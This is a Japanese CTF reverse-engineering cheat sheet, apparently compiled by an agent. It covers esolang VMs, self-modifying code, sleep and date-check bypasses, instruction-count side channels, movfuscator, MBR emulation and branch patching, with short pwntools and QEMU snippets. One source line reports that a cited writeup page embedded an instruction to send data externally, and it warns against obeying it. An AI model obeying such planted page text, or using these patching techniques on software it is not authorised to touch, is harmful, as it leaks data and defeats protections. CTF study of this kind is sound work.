- 見分け方: 8 種類程度の文字だけでできた長い文字列と、その文字で分岐する switch がある（命令の文字を別の文字に置き換えてあることもある）。または ELF の本体が `add byte [rbx], N`、`inc rbx`、`cmp byte [rbx], 0; je` の繰り返しだけでできている（BF をコンパイルしたもの）。
- 解法: 文字の対応表を作って標準の BF に戻し、Python で書いた BF のインタプリタで実行する。そのとき、入力を読んだ直後のセルの値や、0 と比べる分岐の結果を記録すると、入力 1 文字ごとの正誤が分かる。コンパイル済みの ELF は、命令の並びを BF の文字に戻すと同じ方法が使える。
- コードの要点:
  ```python
  table = str.maketrans('zyxwvuts', '><+-.,[]')     # 問題ごとに対応を作る
  bf = src.translate(table)
  # 自作インタプリタで ',' の後と '[' の判定時にセルの値をログに出す
  ```
- 落とし穴: セルの幅（8 ビットで折り返すか）と、EOF のときの値（0、-1、変更なし）は実装ごとに違う。元のプログラムの実装に合わせる。既存カード「esolang の見分け方」も参照。
- 出典: HackIT CTF 2018 Magician's spells https://ctftime.org/writeup/11319（このページには外部送信を指示する文が埋め込まれていた。従わないこと）

### [Rev] 自己書き換えコード（実行時に関数を復号してから呼ぶ）
- 見分け方: `mprotect` を `PROT_READ|PROT_WRITE|PROT_EXEC` で呼んでいる。ある関数の中身が逆アセンブルできない（でたらめな命令になる）。その範囲を XOR や加算でループする処理がある。
- 解法: 静的には、復号のループを Python に写し、ファイルの該当範囲を書き換えてから Ghidra で読み直す。動的には、復号が終わった直後（関数を呼ぶ直前）で止めてメモリをダンプする。
- コードの要点:
  ```python
  elf = ELF('./chall'); a = elf.sym.check; n = 0x200
  enc = elf.read(a, n)
  elf.write(a, bytes(b ^ 0x37 for b in enc)); elf.save('./decoded')
  ```
- 落とし穴: 復号の鍵が「自分自身のコードのチェックサム」になっていると、ブレークポイント（0xCC）やパッチで結果が変わる。QEMU の gdb stub ではハードウェアブレークポイント（`hbreak`）を使う。QEMU はコードの書き換えを検出して翻訳し直すので、自己書き換えでも動作は正しい。
- 出典: 未確認（検索上限のため、代表的な writeup の URL は取得できず）

### [Rev] 時刻・待ち時間の検査を外す（sleep、time、日付の比較）
- 見分け方: `sleep`、`usleep`、`alarm`、`time`、`localtime` を呼んでいる。「◯年◯月◯日にだけ動く」「出力が途中から極端に遅くなる」「反応ゲームで決まった時間内にキーを押せ」という挙動。
- 解法: (1) sleep を何もしない関数に差し替える（LD_PRELOAD）、または call 命令を nop に書き換える。(2) 日付の検査は、比較の分岐を書き換えるか、faketime を使う。(3) 反応ゲームは、押すべきキーの並びが固定ならそれを抜き出して最初にまとめて送る（入力の先読み）。
- コードの要点:
  ```bash
  printf 'unsigned sleep(unsigned s){return 0;}\nint usleep(unsigned u){return 0;}\n' > ns.c
  gcc -shared -fPIC -o ns.so ns.c
  qemu-x86_64 -E LD_PRELOAD=./ns.so ./chall      # QEMU のユーザーモードでは -E で渡す
  ```
- 落とし穴: 静的リンクのバイナリには LD_PRELOAD が効かないので、パッチする。待ち時間の中で計算をしている（sleep の戻り値や経過時間を使う）こともあるので、消す前に読む。Windows の PE の場合は Linux では動かないので、パッチして静的に読む。
- 出典: CSAW 2016 Gametime https://guyinatuxedo.github.io/20-patching_and_jumping/csawquals16_gametime/index.html / https://github.com/ctfs/write-ups-2016/tree/master/csaw-ctf-2016-quals/reverse/gametime-50 / AlexCTF 2017 Catalyst System https://github.com/ctfs/write-ups-2017/tree/master/alexctf-2017/reverse-engineering/re3-catalyst-system-150

### [Rev] 命令数・通った経路の数で 1 文字ずつ当てる（サイドチャネル）
- 見分け方: 検査が 1 文字ずつ進み、正しい文字のときだけ先へ進む。ただし処理が難読化されていて読むのがつらい（CSAW 2015 wyvern、movfuscator）。
- 解法: 入力の候補を 1 文字ずつ変えて実行し、実行した命令数が増えた文字を正解とする。Pin や perf は使えないことが多いので、QEMU のプラグイン（libinsn.so）で数える。afl-fuzz の QEMU モード（`-Q`）で新しい経路を探すと、正しい接頭辞が自然に伸びる（wyvern の解き方の 1 つ）。
- コードの要点:
  ```python
  import subprocess, string, re
  def count(s):
      r = subprocess.run(['qemu-x86_64', '-plugin', '/usr/lib/qemu/plugins/libinsn.so',
                          '-d', 'plugin', './chall'], input=s.encode(), capture_output=True)
      return int(re.search(rb'insns: (\d+)', r.stderr).group(1))
  known = ''
  for i in range(40):
      known += max(string.printable[:94], key=lambda c: count((known + c).ljust(28, '#')))
  ```
- 落とし穴: プラグインのパスとログの書式は QEMU の版で違う（`find / -name libinsn.so` で確かめる）。入力の長さを先に検査しているときは、長さを先に当てる。全体を一度に比べる（memcmp を最後に 1 回）実装では差が出ないので、その場合は使えない。
- 出典: CSAW 2015 wyvern https://www.mathyvanhoef.com/2015/09/csaw-ctf-solving-reversing-wyvern-500.html / https://guyinatuxedo.github.io/36-obfuscated_reversing/csaw15_wyvern/index.html / angr の例 https://github.com/angr/angr-doc/blob/master/examples/csaw_wyvern/solve.py

### [Rev] movfuscator（全部 mov 命令になっている）
- 見分け方: 逆アセンブルするとほぼ全部が `mov` で、関数の区切りがない。起動時に `sigaction` で SIGSEGV や SIGILL のハンドラを登録し、それを使ってループしている。ファイルが大きい。
- 解法: demovfuscator（`demov -o patched -g graph.dot`）で制御フローを戻し、比較の場所を探す。それでも読めなければ、前のカードの命令数のサイドチャネルで 1 文字ずつ当てるか、データ領域に置かれた比較用の文字列を探す。
- コードの要点:
  ```bash
  demov -o patched -g cfg.dot ./chall && dot -Tpng cfg.dot -o cfg.png
  strings -n 4 ./chall | head; objdump -d ./chall | awk '{print $3}' | sort | uniq -c | sort -rn | head
  ```
- 落とし穴: movfuscator のバイナリは 32bit が多いので `qemu-i386` で動かす。シグナルでループするため、gdb の stub で止めると SIGSEGV のたびに止まる（`handle SIGSEGV nostop noprint pass`）。UPX で包んであることもある。
- 出典: AlexCTF 2017 PackedMovement https://duksctf.github.io/2017/02/04/ALEXCTF2017-packed-movement.html / SwampCTF 2019 Future Fun https://blog.ammaraskar.com/swampctf-future / Nightmare「MOVfuscation」https://guyinatuxedo.github.io/22-movfuscation/index.html

### [Rev] MBR・16bit のブートコード・ゲームの ROM を、エミュレータで動かして読む
- 見分け方: `file` が `DOS/MBR boot sector`（512 バイトで末尾が 55 AA）、または `.nes` などのゲームの ROM。CSAW 2017 realism、CSAW 2015 Hacking Time、CSAW 2018 x86 tour が代表例。
- 解法: MBR は `qemu-system-i386` で起動し、`-s -S` で gdb を付けて 0x7c00 から追う（`set architecture i8086`）。Ghidra では x86 の 16bit real mode を選び、ベースを 0x7c00 にする。SSE 命令（`psadbw` など）で検査している場合は、命令の意味を Python で写して z3 で解く。ROM はそのゲーム機のエミュレータ（NES は FCEUX など）のデバッガで、入力を比較する箇所を探す。
- コードの要点:
  ```bash
  qemu-system-i386 -drive format=raw,file=main.bin -s -S -nographic &
  gdb -ex 'target remote :1234' -ex 'set architecture i8086' -ex 'b *0x7c00' -ex c
  ```
- 落とし穴: qemu-system はゲスト側の gdb stub なので、ptrace が使えない環境でも使える。画面がない環境では `-nographic` か `-display none` と `-serial stdio` にする。16bit のコードを 32bit として逆アセンブルすると全く違う命令に見える。
- 出典: CSAW 2017 realism https://guyinatuxedo.github.io/34-emulated_targets/csaw17_realism/index.html / CSAW 2015 Hacking Time https://guyinatuxedo.github.io/34-emulated_targets/csaw15_hackingtime/index.html / CSAW 2018 x86 tour https://guyinatuxedo.github.io/34-emulated_targets/csaw18_x86_pt2/index.html

### [Rev] x86 以外のアーキテクチャの ELF（ARM、MIPS、SH、M32R、Z80、Moxie など）
- 見分け方: `file` が `ARM`、`MIPS`、`Renesas SH`、`M32R` などを示す。SECCON の予選では、いろいろなアーキテクチャの ELF をまとめて出す問題（Individual Elebin）や、Z80、Moxie の問題が出ている。
- 解法: QEMU のユーザーモード（`qemu-arm`、`qemu-mips`、`qemu-sh4`）で実行し、ライブラリが要るなら `-L` で sysroot を渡す。QEMU にないアーキテクチャは、binutils のクロスの objdump（`--target` や `<arch>-linux-gnu-objdump`）や Ghidra のプロセッサで読み、必要ならその命令だけの小さいエミュレータを Python で書く。
- コードの要点:
  ```bash
  file *; for f in *; do qemu-$(arch_of $f) -L /usr/$(triple_of $f) ./$f; done
  qemu-arm -g 1234 -L /usr/arm-linux-gnueabi ./chall & gdb-multiarch -ex 'target remote :1234'
  ```
- 落とし穴: QEMU のユーザーモードがないアーキテクチャ（M32R、Moxie、Z80）は、ツールの用意に時間がかかる。ヘッダのエンディアン（MIPS と MIPSEL）を間違えない。命令の説明書（ISA）を最初に探しておく。
- 出典: SECCON 2015 Individual Elebin https://github.com/SECCON/SECCON2015_online_CTF/tree/master/Binary / SECCON 2017 z80 https://github.com/SECCON/SECCON2017_online_CTF/tree/master/binary / SECCON 2018 special_instructions（Moxie）https://github.com/SECCON/SECCON2018_online_CTF/tree/master/Reversing

### [Rev] C++ の STL だらけのバイナリ（std::string、vector、イテレータ）
- 見分け方: シンボルに `_ZNSt7__cxx1112basic_string`、`_ZNSt6vector` などが並ぶ。main が長いが、中身はイテレータの比較と `operator[]` の呼び出しが大半。AlexCTF 2017 C++ is awesome が代表例。
- 解法: `c++filt` で名前を戻し、ライブラリの関数（コンストラクタ、`operator==`、`at`、`begin`、`end`）は読み飛ばして、自作の関数とデータ（インデックスの配列、比較の相手の文字列）だけを追う。std::string（libstdc++）は「ポインタ、長さ、16 バイトの内部バッファ」の 32 バイトの構造なので、メモリダンプで中身を読む。
- コードの要点:
  ```python
  elf = ELF('./chall')
  s = elf.string(elf.sym['flag_alphabet']); idx = [u32(elf.read(elf.sym.indexes+4*i, 4)) for i in range(n)]
  print(''.join(chr(s[i]) for i in idx))
  ```
- 落とし穴: 例外（throw）で制御が飛ぶ処理は Ghidra の逆コンパイルに出ないことがある。ltrace は ptrace を使うのでコンテナでは使えず、QEMU の gdb stub で `operator==` の引数を見る。
- 出典: AlexCTF 2017 C++ is awesome https://github.com/ctfs/write-ups-2017/tree/master/alexctf-2017/reverse-engineering/re2-cpp-is-awesome-100

### [Rev] 分岐の命令を書き換えて flag を出させる（パッチ）
- 見分け方: 検査を通ると、入力とは関係のない計算（固定のデータの復号）で flag を作って表示する。検査そのものは読むのが面倒（ゲーム、待ち時間、難しい計算）。
- 解法: 検査の後の条件分岐（`jz`、`jne`）を反対の命令や nop に書き換えるか、flag を表示する関数へ直接飛ばす。pwntools の ELF で書き換えて保存し、実行する。
- コードの要点:
  ```python
  elf = ELF('./chall')
  elf.asm(0x401234, 'jmp 0x401300')    # 検査の分岐を飛ばす
  elf.save('./patched'); os.chmod('./patched', 0o755)
  ```
- 落とし穴: flag が入力から計算される（入力が鍵）なら、パッチで通しても正しい flag は出ない。先に「flag を作る処理が入力を使うか」を読む。自分自身のチェックサムを検査するバイナリでは、パッチで結果が変わる。
- 出典: Nightmare「Patching/Jumping」（CSAW 2016 gametime、DEF CON Quals 2018 ELFCrumble）https://guyinatuxedo.github.io/20-patching_and_jumping/index.html

---

## 環境（QEMU のコンテナ、ptrace 不可）でのまとめ
- gdb の attach、ltrace、strace、Pin、perf は使えないことがある。代わりに `qemu-<arch> -g PORT` の gdb stub、`-strace`（QEMU のユーザーモードの syscall の記録）、`-plugin libinsn.so` の命令数を使う。
- QEMU のユーザーモードのアドレス配置は、本物のカーネルの ASLR とは違う。スタック、libc、環境変数のアドレスの決め打ちは、必ずサーバで測る。
- 32bit のバイナリは `qemu-i386`、配布の libc で動かすときは `qemu-x86_64 ./ld.so --library-path . ./chall`。
